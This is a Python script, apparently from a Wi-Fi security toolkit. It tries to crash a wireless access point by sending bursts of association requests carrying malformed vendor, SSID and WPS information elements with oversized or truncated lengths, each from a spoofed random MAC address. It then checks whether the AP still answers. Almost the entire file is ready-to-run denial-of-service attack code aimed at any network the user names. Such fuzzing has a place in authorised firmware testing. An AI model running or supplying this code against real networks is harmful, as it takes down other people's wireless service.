#!/usr/bin/env python3
"""Crash attempt that does not need the WPS daemon: malformed association IEs.

The AP's WLAN layer parses the assoc request (including vendor/WPS IEs) before
any EAP traffic, so this works even while WPS rejects class-2 frames. After the
burst the script tries a clean assoc; silence means the AP went down.
"""
from __future__ import annotations

import argparse
import asyncio
import logging
import random
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

from wifit3.campaigns.auth_assoc import auth_req, assoc_req  # noqa: E402
from wifit3.device.manager import wlan_ifaces  # noqa: E402
from wifit3.dot11 import str_to_mac  # noqa: E402
from wifit3.models import AccessPoint  # noqa: E402


def fresh_mac(bssid: bytes) -> bytes:
    while True:
        b = bytes([0x02] + [random.randrange(256) for _ in range(5)])
        if b != bssid:
            return b


VARIANTS = [
    ("vendor IE len 255 truncated", b"\xdd\xff" + b"A" * 4),
    ("SSID IE len 255 truncated", b"\x00\xff" + b"C" * 8),
    ("WPS attr len 0xffff", b"\xdd\x10\x00\x50\xf2\x04\x10\x4a\xff\xff" + b"D" * 8),
    ("WPS attr len 0x7fff", b"\xdd\x7f\x00\x50\xf2\x04\x10\x4a\x7f\xff" + b"E" * 8),
    ("zero-len vendor IE", b"\xdd\x00"),
    ("64 tiny vendor IEs", b"\xdd\x02\x00\x00" * 64),
    ("IE len 255 wps oui", b"\xdd\xff\x00\x50\xf2\x04" + b"F" * 4),
    ("one giant vendor IE", b"\xdd\x80\x00\x50\xf2\x04" + b"G" * 64),
]


async def try_assoc(iface, bssid, mac, ssid, channel, trailer, wait=1.0):
    await iface.send_no_wait(auth_req(bssid, mac))
    await asyncio.sleep(0.05)
    await iface.send_no_wait(assoc_req(bssid, mac, ssid, trailer, channel=channel))
    await asyncio.sleep(wait)


async def run(args) -> int:
    ifaces = wlan_ifaces()
    if not ifaces:
        print("[-] no supported USB adapter")
        return 1
    iface = ifaces[0]
    if not await iface.connect():
        print("[-] adapter connect failed")
        return 1
    ap = AccessPoint(bssid=args.bssid.lower(), ssid=args.ssid, channel=args.channel, wps=True)
    bssid = str_to_mac(ap.bssid)
    await iface.set_channel(ap.channel)

    for name, trailer in VARIANTS:
        for _ in range(args.repeat):
            mac = fresh_mac(bssid)
            await try_assoc(iface, bssid, mac, ap.ssid or "", args.channel, trailer, wait=0.6)
        print(f"[*] sent {name}")

    print("[*] probing with a clean assoc")
    from wifit3.campaigns.auth_assoc import Association
    from wifit3.dot11.wsc.assoc_ie import WPS_REQ_REGISTRAR, wps_assoc_ie
    mac = fresh_mac(bssid)
    assoc = Association(iface, ap.bssid, ap.ssid or "", args.channel, our_mac=mac,
                        assoc_trailer_ies=wps_assoc_ie(WPS_REQ_REGISTRAR, False),
                        auth_timeout=0.8, assoc_timeout=1.0)
    assoc.start()
    try:
        ok = await assoc.associate(attempts=2)
    finally:
        assoc.stop()
    print("[=] AP answered assocs (no crash visible)" if ok else "[=] no answer (AP may be down)")
    try:
        await iface.close()
    except Exception:
        pass
    return 0


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("bssid")
    parser.add_argument("--ssid", default="")
    parser.add_argument("--channel", type=int, default=6)
    parser.add_argument("--repeat", type=int, default=3)
    args = parser.parse_args()
    logging.basicConfig(level=logging.WARNING, format="%(levelname)s %(name)s: %(message)s")
    return asyncio.run(run(args))


if __name__ == "__main__":
    raise SystemExit(main())
